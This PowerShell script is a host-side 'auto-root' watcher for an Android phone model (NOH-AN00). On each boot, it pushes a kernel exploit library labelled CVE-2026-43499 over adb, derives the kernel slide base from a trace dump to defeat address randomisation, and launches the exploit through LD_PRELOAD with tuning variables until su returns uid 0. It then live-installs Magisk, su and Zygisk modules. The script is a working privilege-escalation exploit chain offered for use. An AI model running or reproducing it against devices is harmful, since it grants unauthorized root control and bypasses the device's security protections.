<#
.SYNOPSIS
    NOH-AN00 auto-root + auto-Magisk watcher (host side).

.DESCRIPTION
    Per boot:
      1. wait for boot_completed
      2. if the Magisk su channel already works -> nothing to do
      3. otherwise run the CVE-2026-43499 exploit (ROOT_SHELL_ONLY + KEEP_PERM)
         and wait for `su -c 'id -u'` == 0
      4. run the Magisk live-install chain (magiskd + su + manager policies,
         zygisk forced off because libzygisk crashes zygote on NOH)
      5. verify /debug_ramdisk/su and log the result

    Boots are detected with /proc/uptime (monotonic decreasing => new boot).
    boot_id is NOT used: the exploit intentionally rewrites the boot_id slide
    target, which made older versions believe a new boot had started and run
    the exploit twice in one boot (two concurrent root runners).

.PARAMETER AutoRebootOnFail
    Reboot when the exploit does not succeed on a boot (default: wait).
.PARAMETER Once
    Process one boot then exit.
#>
param(
    [switch]$AutoRebootOnFail,
    [switch]$Once
)

$ErrorActionPreference = "Continue"
$adb      = "adb"
$repo     = Join-Path $PSScriptRoot "IonStack-HW"
$soSrc    = Join-Path $repo "build\WLZ-AN00\bin\cve-2026-43499"
$payload  = Join-Path $PSScriptRoot "NOH-Probe\lio-port\bin\magisk-payload"
$magiskApk= Join-Path $PSScriptRoot "NOH-Probe\lio-port\bin\Magisk-31.1.apk"
$chainSrc = Join-Path $PSScriptRoot "tools\magisk_chain.sh"
$setupSrc = Join-Path $PSScriptRoot "tools\magisk_setup_patched.sh"
$suSrc    = Join-Path $PSScriptRoot "tools\su"
$logDir   = Join-Path $PSScriptRoot "NOH-Probe\logs"
$logFile  = Join-Path $logDir "autoroot.txt"

New-Item -ItemType Directory -Force -Path $logDir | Out-Null

function Log([string]$msg) {
    $line = "[{0}] {1}" -f (Get-Date -Format "yyyy-MM-dd HH:mm:ss"), $msg
    Add-Content -Path $logFile -Value $line -Encoding UTF8
    Write-Host $line
}

function Adb([string]$cmd) {
    $out = & $adb shell $cmd 2>&1
    return (($out | ForEach-Object { ($_ -replace "`e\[[0-9;]*m", "").TrimEnd() }) -join "`n")
}

function Wait-Boot([int]$timeoutSec = 600) {
    $deadline = (Get-Date).AddSeconds($timeoutSec)
    while ((Get-Date) -lt $deadline) {
        $dev = & $adb devices 2>&1 | Select-String "device$"
        if ($dev) {
            if ((Adb "getprop sys.boot_completed") -eq "1") { return $true }
        }
        Start-Sleep -Seconds 2
    }
    return $false
}

function Get-Uptime {
    $u = Adb "cat /proc/uptime"
    if ($u -match '^\s*([0-9]+)') { return [int]$Matches[1] }
    return -1
}

function Ensure-Remote([string]$localPath, [string]$devPath, [string]$mode = "755") {
    $leaf = Split-Path $devPath -Leaf
    $present = Adb "ls $devPath 2>/dev/null"
    if ($present -match [regex]::Escape($leaf)) { return "present" }
    if (-not (Test-Path $localPath)) { return "missing-local" }
    & $adb push $localPath $devPath 2>&1 | Out-Null
    Adb "chmod $mode $devPath; sync" | Out-Null
    return "pushed"
}

function Ensure-Tools {
    $r = @{}
    $r["cve.so"] = Ensure-Remote $soSrc "/data/local/tmp/cve.so"
    $r["su"]     = Ensure-Remote $suSrc "/data/local/tmp/su"
    $r["chain"]  = Ensure-Remote $chainSrc "/data/local/tmp/magisk_chain.sh"
    # Always refresh the small control scripts (they evolve between runs; the
    # lazy Ensure-Remote above would leave stale copies on the device).
    foreach ($pair in @(
        @($chainSrc, "/data/local/tmp/magisk_chain.sh"),
        @($suSrc, "/data/local/tmp/su"),
        @((Join-Path $PSScriptRoot "tools\zygisk_guard.sh"), "/data/local/tmp/zygisk_guard.sh"),
        @((Join-Path $PSScriptRoot "tools\zygisk_stage_b.sh"), "/data/local/tmp/zygisk_stage_b.sh"),
        @((Join-Path $PSScriptRoot "tools\zygisk_stage_d.sh"), "/data/local/tmp/zygisk_stage_d.sh")
    )) {
        if (Test-Path $pair[0]) {
            & $adb push $pair[0] $pair[1] 2>&1 | Out-Null
            Adb ("chmod 755 " + $pair[1]) | Out-Null
        }
    }
    # Magisk live-install payload (large, only pushed when absent)
    $files = @(
        @("$payload\arm64-v8a\busybox",   "/data/local/tmp/magisk-adb/busybox"),
        @("$payload\arm64-v8a\magisk",    "/data/local/tmp/magisk-adb/magisk"),
        @("$payload\arm64-v8a\magisk32",  "/data/local/tmp/magisk-adb/magisk32"),
        @("$payload\arm64-v8a\magiskboot","/data/local/tmp/magisk-adb/magiskboot"),
        @("$payload\arm64-v8a\magiskinit","/data/local/tmp/magisk-adb/magiskinit"),
        @("$payload\arm64-v8a\magiskpolicy","/data/local/tmp/magisk-adb/magiskpolicy"),
        @("$payload\assets\util_functions.sh","/data/local/tmp/magisk-adb/assets/util_functions.sh"),
        @("$payload\assets\boot_patch.sh", "/data/local/tmp/magisk-adb/assets/boot_patch.sh"),
        @("$payload\assets\module_installer.sh","/data/local/tmp/magisk-adb/assets/module_installer.sh"),
        @($setupSrc, "/data/local/tmp/magisk-adb/setup.sh")
    )
    Adb "mkdir -p /data/local/tmp/magisk-adb/assets" | Out-Null
    $pushed = 0
    foreach ($f in $files) {
        $st = Ensure-Remote $f[0] $f[1]
        if ($st -eq "pushed") { $pushed++ }
    }
    Log ("tools: cve.so={0} su={1} chain={2} payload-pushed={3}" -f $r["cve.so"], $r["su"], $r["chain"], $pushed)
}

function Get-SlideBase {
    for ($try = 0; $try -lt 15; $try++) {
        $out = Adb "/data/local/tmp/trace_dump"
        foreach ($l in ($out -split "`n")) {
            if ($l -match "RAW .*eid=63") {
                $m = [regex]::Match($l, "f16=([0-9a-f]{16}).*f40=(\d+).*fun=worker_thread")
                if ($m.Success) {
                    $caller = [Convert]::ToUInt64($m.Groups[1].Value, 16)
                    $off = [int]$m.Groups[2].Value
                    $siteW = $caller - [uint64]$off
                    $wlzW = [uint64]0x102910
                    $k = [int64]($siteW % 0x80000) - [int64]($wlzW % 0x80000)
                    if ($k -gt 0x40000) { $k -= 0x80000 }
                    elseif ($k -lt -0x40000) { $k += 0x80000 }
                    $w = [uint64]([int64]$wlzW + $k)
                    return ($siteW - $w)
                }
            }
        }
        Start-Sleep -Milliseconds 600
    }
    return $null
}

function Test-Root {
    $id = (Adb "/data/local/tmp/su -c 'id -u'").Trim()
    return ($id -eq "0")
}

function Trigger-Root {
    if (Test-Root) { Log "exploit: already rooted on this boot"; return $true }
    $base = Get-SlideBase
    if (-not $base) { Log "exploit: slide base not found"; return $false }
    $hex = "{0:x}" -f $base
    Log "exploit: base=0x$hex launching"
    $envStr = "LD_PRELOAD=/data/local/tmp/cve.so EXP_LOG=1 EXP_SYNC_LOG=1 SLIDE_BASE=0x$hex " +
              "HOG_MB=384 TWO_REQUEUE=1 EXP_NO_SYSCALL_CHECK=1 KERNEL_PAGE_TRIES=3 " +
              "ROOTSVC=1 SVC_SID=73 SVC_FINAL_INIT=1 SVC_CTX_NAME=off " +
              "EXPLOIT_ATTEMPTS=8 SVC_PERM=1 SKIP_CGROUP=1 SKIP_HU=1 NO_KEEPER=1 " +
              "ROOT_SHELL_ONLY=1 KEEP_PERM=1 PTY_RELAY=1"
    Adb "rm -rf /data/local/tmp/root_owner; rm -f /data/local/tmp/root_cmd /data/local/tmp/root_out /data/local/tmp/root_done" | Out-Null
    Adb "cd /data/local/tmp; rm -f exp.log child.log; nohup env $envStr /system/bin/true > /data/local/tmp/child.log 2>&1 &" | Out-Null

    $deadline = (Get-Date).AddMinutes(20)
    while ((Get-Date) -lt $deadline) {
        Start-Sleep -Seconds 3
        $tail = Adb "tail -c 2500 /data/local/tmp/child.log 2>/dev/null"
        if ($tail -match "KEEP_PERM holding|root command runner") {
            Start-Sleep -Seconds 2
            if (Test-Root) { Log "exploit: ROOT CONFIRMED"; return $true }
        }
        if (-not (Adb "id -u")) { Log "exploit: device disappeared"; return $false }
    }
    Log "exploit: timed out"
    return $false
}

function Invoke-MagiskChain {
    # The chain needs root; the root channel can briefly be served by a
    # non-root runner right after the exploit (claim race), so verify and
    # retry a few times before declaring failure.
    for ($try = 1; $try -le 3; $try++) {
        Log "magisk: running live-install chain (try $try/3)"
        Adb "rm -f /data/local/tmp/chain.log; nohup /data/local/tmp/su -c 'sh /data/local/tmp/magisk_chain.sh > /data/local/tmp/chain.log 2>&1' >/dev/null 2>&1 &" | Out-Null
        $deadline = (Get-Date).AddMinutes(5)
        while ((Get-Date) -lt $deadline) {
            Start-Sleep -Seconds 3
            $chain = Adb "cat /data/local/tmp/chain.log 2>/dev/null"
            if ($chain -match "magisk_chain done") { break }
        }
        $v = Adb "/debug_ramdisk/magisk -v 2>/dev/null"
        $su = Adb "/debug_ramdisk/su -c 'id -u' 2>/dev/null"
        Log "magisk: version='$v' su-uid='$su'"
        if ($su.Trim() -eq "0") { return $true }
        $chainLog = Adb "tail -4 /data/local/tmp/chain.log 2>/dev/null"
        Log "magisk: chain attempt $try failed: $chainLog"
        Start-Sleep -Seconds 8
    }
    return $false
}

# ---------------------------------------------------------------------------
Log "=== autoroot+magisk watcher started (pid=$PID) ==="
$lastUptime = -1
$consecutiveFailures = 0
$maxConsecutiveFailures = 8

while ($true) {
    if (-not (Wait-Boot)) { Log "wait: no boot"; Start-Sleep -Seconds 5; continue }
    $uptime = Get-Uptime
    if ($uptime -lt 0) { Start-Sleep -Seconds 5; continue }

    $newBoot = ($lastUptime -lt 0) -or ($uptime -lt $lastUptime)
    if (-not $newBoot) { Start-Sleep -Seconds 5; continue }   # same boot: idle
    Log "new boot detected (uptime=${uptime}s)"
    Start-Sleep -Seconds 30
    Ensure-Tools

    # Root (idempotent)
    $ok = Test-Root
    if (-not $ok) { $ok = Trigger-Root }

    if (-not $ok) {
        $consecutiveFailures++
        Log "boot: FAILED to obtain root (consecutive=$consecutiveFailures/$maxConsecutiveFailures)"
        $lastUptime = Get-Uptime
        if ($AutoRebootOnFail -and $consecutiveFailures -lt $maxConsecutiveFailures) {
            Log "auto-reboot on failure"
            & $adb reboot 2>&1 | Out-Null
            Start-Sleep -Seconds 20
            $lastUptime = -1
            continue
        }
        if ($Once) { break }
        Start-Sleep -Seconds 60
        continue
    }

    $consecutiveFailures = 0
    # Magisk live install (idempotent; skips when magiskd already up)
    $magiskOk = Invoke-MagiskChain
    if ($magiskOk) {
        Log "boot: ROOT + MAGISK ready (su -c '...' works, magiskd up)"
    } else {
        Log "boot: root OK but Magisk chain did not verify"
    }
    # ----- Zygisk/Vector post-boot verification + guard stable mark --------
    # The device-side delayed stable marker can be lost when the root channel's
    # shell is reaped; the PC watcher is long-lived, so it waits the injection
    # window and marks the boot stable from here. An armed-but-never-stable boot
    # is what makes zygisk_guard disable the modules after 2 crashes.
    if ($magiskOk) {
        $mods = Adb "/dev/.hagisk_dev/hu -c 'ls /data/adb/modules 2>/dev/null'"
        if ($mods -match "zygisksu" -or $mods -match "zygisk_vector") {
            Start-Sleep -Seconds 120
            $bc = (Adb "getprop sys.boot_completed").Trim()
            $md = (Adb "pidof magiskd").Trim()
            $vp = (Adb "pidof vectord").Trim()
            Log ("post-boot: boot_completed=$bc magiskd=$md vectord=$vp")
            if ($bc -eq "1" -and $md) {
                $st = Adb "/dev/.hagisk_dev/hu -c 'sh /data/local/tmp/zygisk_guard.sh stable' 2>&1"
                $stLast = ($st -split "`n" | Where-Object { $_.Trim() } | Select-Object -Last 1)
                Log ("post-boot: guard stable -> " + $stLast)
            } else {
                Log "post-boot: boot not healthy, guard stable skipped (this boot counts as a failure)"
            }
        }
    }
    $lastUptime = Get-Uptime
    if ($Once) { break }
    Log "watching for next boot..."
}
Log "=== watcher stopped ==="




